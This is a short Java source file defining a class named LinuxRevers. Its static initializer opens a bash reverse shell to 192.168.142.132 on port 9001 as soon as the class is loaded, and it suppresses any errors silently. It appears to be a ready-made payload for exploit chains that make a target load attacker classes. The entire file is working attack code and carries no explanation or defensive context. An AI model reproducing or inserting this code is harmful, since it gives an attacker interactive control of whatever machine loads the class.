package com.nk7;

public class LinuxRevers {
    static {
        try {
            Runtime rt = Runtime.getRuntime();
            String[] commands = {"/bin/bash", "-c", "bash -i >& /dev/tcp/192.168.142.132/9001 0>&1"};
            Process pc = rt.exec(commands);
            pc.waitFor();
        } catch (Exception e) {
        }
    }
}
